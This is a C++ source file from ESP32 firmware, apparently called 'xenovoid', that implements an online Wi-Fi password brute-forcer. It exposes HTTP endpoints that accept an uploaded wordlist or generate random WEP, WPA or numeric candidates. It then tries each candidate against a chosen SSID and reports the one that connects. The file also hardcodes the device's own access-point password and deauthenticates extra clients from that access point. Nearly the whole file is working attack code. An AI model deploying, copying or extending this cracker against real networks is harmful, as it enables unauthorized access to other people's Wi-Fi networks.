#include "bruteforce.h"

#include <WiFi.h>
#include <esp_wifi.h>

#include <array>
#include <cstdio>
#include <cstring>
#include <vector>

#include "webserver.h"

namespace xenovoid {
namespace bruteforce {
namespace {

using xenovoid::web::server;

constexpr unsigned long WIFI_TEST_TIMEOUT_MS = 4500;
constexpr unsigned long WIFI_TEST_RETRY_DELAY_MS = 150;
constexpr unsigned long WIFI_TEST_CONNECT_CHECK_MS = 60;
constexpr unsigned long WIFI_TEST_FAIL_PAUSE_MS = 120;
constexpr unsigned long WIFI_TEST_WARMUP_MS = 1000;
constexpr int WIFI_AUTO_DEFAULT_COUNT = 400;
constexpr int WIFI_AUTO_MAX_COUNT = 1200;
constexpr int WIFI_AUTO_MIN_COUNT = 50;
constexpr char WIFI_AP_SSID[] = "XENOVOID";
constexpr char WIFI_AP_PASSWORD[] = "VSZ6661997";
constexpr unsigned long AP_SLOT_IDLE_RESET_MS = 6000;

bool wifiTestRunning = false;
bool wifiTestReady = false;
unsigned long wifiTestStartTimestamp = 0;
unsigned long wifiTestStopTimestamp = 0;
bool wifiTestModeConfigured = false;
String currentTestSSID = "";
int totalPasswords = 0;
int testedPasswords = 0;
String lastTestedPassword = "";
String validPassword = "";
String uploadBuffer = "";
std::vector<String> passwordList;

WiFiEventId_t apConnectHandler = 0;
WiFiEventId_t apDisconnectHandler = 0;
std::array<uint8_t, 6> primaryStationMac = {0};
bool primaryStationLocked = false;
unsigned long lastStationHeartbeatMs = 0;

String macToString(const uint8_t *mac) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return String(buf);
}

void resetPrimaryStationLock() {
  primaryStationMac.fill(0);
  primaryStationLocked = false;
  lastStationHeartbeatMs = millis();
}

bool isPrimaryStation(const uint8_t *mac) {
  return primaryStationLocked && std::memcmp(primaryStationMac.data(), mac, 6) == 0;
}

void rememberPrimaryStation(const uint8_t *mac) {
  std::memcpy(primaryStationMac.data(), mac, 6);
  primaryStationLocked = true;
  lastStationHeartbeatMs = millis();
}

void handleStationConnected(const uint8_t *mac, uint16_t aid) {
  uint8_t stationCount = WiFi.softAPgetStationNum();
  String macStr = macToString(mac);
  lastStationHeartbeatMs = millis();
  if (primaryStationLocked && stationCount == 1 && !isPrimaryStation(mac)) {
    Serial.printf("[ap_guard] обнаружен устаревший основной клиент, передаю слот %s\n", macStr.c_str());
    rememberPrimaryStation(mac);
    return;
  }
  if (!primaryStationLocked) {
    rememberPrimaryStation(mac);
    Serial.printf("[ap_guard] первичный клиент %s подключен (stations=%u)\n", macStr.c_str(), stationCount);
    return;
  }

  if (isPrimaryStation(mac)) {
    Serial.printf("[ap_guard] основной клиент %s переподключился (stations=%u)\n", macStr.c_str(), stationCount);
    return;
  }

  if (stationCount > 1) {
    uint16_t targetAid = aid ? aid : 0;
    esp_err_t err = esp_wifi_deauth_sta(targetAid);
    bool kicked = (err == ESP_OK);
    Serial.printf("[ap_guard] вторичный клиент %s (aid=%u) %s (stations=%u)\n", macStr.c_str(), targetAid, kicked ? "отключен" : "не отключился", stationCount);
  }
}

void handleStationDisconnected(const uint8_t *mac) {
  lastStationHeartbeatMs = millis();
  if (isPrimaryStation(mac)) {
    Serial.printf("[ap_guard] основной клиент %s отключился\n", macToString(mac).c_str());
    resetPrimaryStationLock();
  }
}

void maintainApGuard() {
  if (!primaryStationLocked) return;
  uint8_t stationCount = WiFi.softAPgetStationNum();
  if (stationCount == 0 && (millis() - lastStationHeartbeatMs) > AP_SLOT_IDLE_RESET_MS) {
    Serial.println("[ap_guard] нет клиентов, сбрасываю слот");
    resetPrimaryStationLock();
  }
}

void ensureApGuardHandlers() {
  if (apConnectHandler && apDisconnectHandler) return;
  apConnectHandler = WiFi.onEvent([](system_event_id_t, system_event_info_t info) {
    handleStationConnected(info.sta_connected.mac, info.sta_connected.aid);
  }, SYSTEM_EVENT_AP_STACONNECTED);
  apDisconnectHandler = WiFi.onEvent([](system_event_id_t, system_event_info_t info) {
    handleStationDisconnected(info.sta_disconnected.mac);
  }, SYSTEM_EVENT_AP_STADISCONNECTED);
  Serial.println("[ap_guard] event handlers installed");
}

enum class WifiAutoProfile {
  kOpen = 0,
  kWep,
  kWpa
};

WifiAutoProfile resolveAutoProfile(const String &secLabel) {
  String lower = secLabel;
  lower.toLowerCase();
  if (lower.indexOf("wep") >= 0) return WifiAutoProfile::kWep;
  if (lower.indexOf("open") >= 0 || lower.indexOf("secured") >= 0) return WifiAutoProfile::kOpen;
  return WifiAutoProfile::kWpa;
}

String randomHexString(size_t length) {
  String out;
  out.reserve(length);
  const char *hex = "0123456789abcdef";
  for (size_t i = 0; i < length; ++i) {
    int v = esp_random() & 0x0F;
    out += hex[v];
  }
  return out;
}

String randomDigitString(size_t length) {
  String out;
  out.reserve(length);
  for (size_t i = 0; i < length; ++i) {
    out += char('0' + (esp_random() % 10));
  }
  return out;
}

String randomAlphaNum(size_t length, bool mixedCase) {
  String out;
  out.reserve(length);
  for (size_t i = 0; i < length; ++i) {
    uint32_t r = esp_random();
    if (r % 3 == 0) {
      out += char('0' + (r % 10));
    } else {
      bool upper = mixedCase && ((r >> 5) & 1);
      char base = upper ? 'A' : 'a';
      out += char(base + (r % 26));
    }
  }
  return out;
}

void buildAutoPasswords(WifiAutoProfile profile, int count) {
  passwordList.clear();
  passwordList.reserve(count);
  for (int i = 0; i < count; ++i) {
    switch (profile) {
      case WifiAutoProfile::kWep: {
        int len = (esp_random() % 2 == 0) ? 10 : 26;
        passwordList.push_back(randomHexString(len));
        break;
      }
      case WifiAutoProfile::kWpa: {
        bool mixed = (esp_random() % 2) == 0;
        int len = 8 + (esp_random() % 9);
        passwordList.push_back(randomAlphaNum(len, mixed));
        break;
      }
      case WifiAutoProfile::kOpen:
      default: {
        passwordList.push_back(randomDigitString(8));
        break;
      }
    }
  }
}

void waitForWiFiIdle(unsigned long timeoutMs = 1000) {
  unsigned long start = millis();
  while (WiFi.status() != WL_DISCONNECTED && (millis() - start) < timeoutMs) {
    delay(10);
  }
}

void setupSoftApInternal() {
  WiFi.disconnect();
  waitForWiFiIdle();
  WiFi.mode(WIFI_AP_STA);
  IPAddress apIP(10, 6, 6, 6);
  IPAddress gateway(10, 6, 6, 6);
  IPAddress subnet(255, 255, 255, 0);
  WiFi.softAPConfig(apIP, gateway, subnet);
  WiFi.softAP(WIFI_AP_SSID, WIFI_AP_PASSWORD);
  resetPrimaryStationLock();
}

void processWifiTest() {
  if (!wifiTestRunning || testedPasswords >= totalPasswords) {
    wifiTestRunning = false;
    wifiTestStopTimestamp = millis();
    wifiTestModeConfigured = false;
    setupSoftApInternal();
    return;
  }

  if (!wifiTestReady) {
    if (millis() - wifiTestStartTimestamp >= WIFI_TEST_WARMUP_MS) {
      wifiTestReady = true;
    } else {
      return;
    }
  }

  if (!wifiTestModeConfigured) {
    WiFi.disconnect(false);  // keep AP interface alive while cycling station
    waitForWiFiIdle();
    WiFi.mode(WIFI_AP_STA);
    WiFi.softAP(WIFI_AP_SSID, WIFI_AP_PASSWORD);
    wifiTestModeConfigured = true;
  }

  lastTestedPassword = passwordList[testedPasswords];
  Serial.printf("[wifi_test] Пробую пароль %s\n", lastTestedPassword.c_str());

  WiFi.disconnect(false);
  waitForWiFiIdle();
  delay(20);
  WiFi.begin(currentTestSSID.c_str(), lastTestedPassword.c_str());

  unsigned long startTime = millis();
  bool connected = false;
  wl_status_t status = WL_DISCONNECTED;
  while ((millis() - startTime) < WIFI_TEST_TIMEOUT_MS) {
    status = WiFi.status();
    if (status == WL_CONNECTED) {
      connected = true;
      break;
    }
    if (status == WL_NO_SSID_AVAIL || status == WL_CONNECT_FAILED) {
      break;
    }
    server.handleClient();
    delay(WIFI_TEST_CONNECT_CHECK_MS);
  }

  if (connected) {
    String connectedSSID = WiFi.SSID();
    String localIp = WiFi.localIP().toString();
    Serial.printf("[wifi_test] connected to SSID='%s' (expected '%s'), IP=%s\n", connectedSSID.c_str(), currentTestSSID.c_str(), localIp.c_str());

    if (connectedSSID == currentTestSSID) {
      validPassword = lastTestedPassword;
      delay(200);
      WiFi.disconnect(false);
      waitForWiFiIdle();
      wifiTestRunning = false;
      wifiTestStopTimestamp = millis();
      delay(100);
      setupSoftApInternal();
      wifiTestModeConfigured = false;
      return;
    }
    Serial.println("[wifi_test] connected to different SSID, ignoring и продолжаем");
  }

  WiFi.disconnect(false);
  waitForWiFiIdle();
  testedPasswords++;
  delay(WIFI_TEST_FAIL_PAUSE_MS);
}

void handleWifiUpload() {
  HTTPUpload &upload = server.upload();

  if (upload.status == UPLOAD_FILE_START) {
    uploadBuffer.clear();
    currentTestSSID = server.arg("ssid");
    Serial.printf("[wifi_test] start upload for SSID=%s\n", currentTestSSID.c_str());
  } else if (upload.status == UPLOAD_FILE_WRITE) {
    uploadBuffer.reserve(uploadBuffer.length() + upload.currentSize);
    for (size_t i = 0; i < upload.currentSize; ++i) {
      uploadBuffer += static_cast<char>(upload.buf[i]);
    }
  } else if (upload.status == UPLOAD_FILE_END) {
    Serial.printf("[wifi_test] upload finished, size=%u\n", static_cast<unsigned>(upload.currentSize));
  }
}

void handleWifiTestPost() {
  if (wifiTestRunning) {
    server.send(400, "application/json", "{\"status\":\"error\",\"message\":\"test already running\"}");
    return;
  }

  if (currentTestSSID.length() == 0) {
    server.send(400, "application/json", "{\"status\":\"error\",\"message\":\"missing ssid\"}");
    return;
  }

  passwordList.clear();
  String content = "";
  for (size_t i = 0; i < static_cast<size_t>(uploadBuffer.length()); ++i) {
    char c = uploadBuffer[i];
    if (c == ' ' || c == '\n' || c == '\r' || c == '\t') {
      if (content.length() > 0) {
        passwordList.push_back(content);
        content = "";
      }
    } else {
      content += c;
    }
  }
  if (content.length() > 0) passwordList.push_back(content);

  totalPasswords = passwordList.size();
  testedPasswords = 0;
  lastTestedPassword = "";
  validPassword = "";
  wifiTestRunning = true;
  wifiTestReady = false;
  wifiTestStartTimestamp = millis();
  wifiTestStopTimestamp = 0;
  wifiTestModeConfigured = false;

  Serial.printf("[wifi_test] загружено %d паролей, запуск теста\n", totalPasswords);

  String resp = "{\"status\":\"started\",\"total\":" + String(totalPasswords) + "}";
  server.send(200, "application/json", resp);

  uploadBuffer.clear();
}

void handleWifiAuto() {
  if (wifiTestRunning) {
    server.send(400, "application/json", "{\"status\":\"error\",\"message\":\"test already running\"}");
    return;
  }
  if (!server.hasArg("ssid")) {
    server.send(400, "application/json", "{\"status\":\"error\",\"message\":\"missing ssid\"}");
    return;
  }
  String ssid = server.arg("ssid");
  currentTestSSID = ssid;
  String sec = server.hasArg("sec") ? server.arg("sec") : "secured";
  int requested = server.hasArg("count") ? server.arg("count").toInt() : WIFI_AUTO_DEFAULT_COUNT;
  if (requested <= 0) requested = WIFI_AUTO_DEFAULT_COUNT;
  if (requested > WIFI_AUTO_MAX_COUNT) requested = WIFI_AUTO_MAX_COUNT;
  if (requested < WIFI_AUTO_MIN_COUNT) requested = WIFI_AUTO_MIN_COUNT;

  WifiAutoProfile profile = resolveAutoProfile(sec);
  buildAutoPasswords(profile, requested);

  totalPasswords = passwordList.size();
  testedPasswords = 0;
  lastTestedPassword = "";
  validPassword = "";
  wifiTestRunning = true;
  wifiTestReady = false;
  wifiTestStartTimestamp = millis();
  wifiTestStopTimestamp = 0;
  wifiTestModeConfigured = false;

  Serial.printf("[wifi_test] auto profile=%d count=%d\n", static_cast<int>(profile), totalPasswords);

  String resp = "{\"status\":\"started\",\"mode\":\"auto\",\"total\":" + String(totalPasswords) + "}";
  server.send(200, "application/json", resp);
}

void handleWifiStatus() {
  String json = "{";
  json += "\"running\":" + String(wifiTestRunning ? "true" : "false") + ",";
  json += "\"total\":" + String(totalPasswords) + ",";
  json += "\"tested\":" + String(testedPasswords) + ",";
  json += "\"current_password\":\"" + lastTestedPassword + "\",";
  json += "\"valid_password\":\"" + validPassword + "\",";
  unsigned long referenceTs = wifiTestRunning ? millis() : wifiTestStopTimestamp;
  unsigned long elapsed = (wifiTestRunning || wifiTestStopTimestamp > 0) ? (referenceTs - wifiTestStartTimestamp) : 0;
  double rate = (elapsed > 0 && testedPasswords > 0) ? (static_cast<double>(testedPasswords) * 1000.0 / static_cast<double>(elapsed)) : 0.0;
  unsigned long remaining = (totalPasswords > testedPasswords && rate > 0.0)
                               ? static_cast<unsigned long>(((totalPasswords - testedPasswords) / rate)) * 1000UL
                               : 0;
  json += "\"elapsed_ms\":" + String(elapsed) + ",";
  json += "\"eta_ms\":" + String(remaining) + ",";
  json += "\"rate_pps\":" + String(rate, 2);
  json += "}";
  server.send(200, "application/json", json);
}

void handleWifiStop() {
  wifiTestRunning = false;
  passwordList.clear();
  wifiTestStopTimestamp = millis();
  wifiTestModeConfigured = false;
  WiFi.disconnect(false);
  waitForWiFiIdle();
  setupSoftApInternal();
  lastTestedPassword = "";
  server.send(200, "application/json", "{\"status\":\"stopped\"}");
}

}  // namespace

void registerHttpEndpoints() {
  server.on("/wifi_test", HTTP_POST, handleWifiTestPost, handleWifiUpload);
  server.on("/wifi_auto", HTTP_POST, handleWifiAuto);
  server.on("/wifi_status", HTTP_GET, handleWifiStatus);
  server.on("/wifi_stop", HTTP_GET, handleWifiStop);
}

void setupAccessPoint() {
  ensureApGuardHandlers();
  setupSoftApInternal();
}

void releaseApClientSlot() {
  Serial.println("[ap_guard] manual slot release requested");
  resetPrimaryStationLock();
}

void loop() {
  maintainApGuard();
  if (wifiTestRunning) {
    processWifiTest();
  }
}

bool isTestRunning() {
  return wifiTestRunning;
}

}  // namespace bruteforce
}  // namespace xenovoid
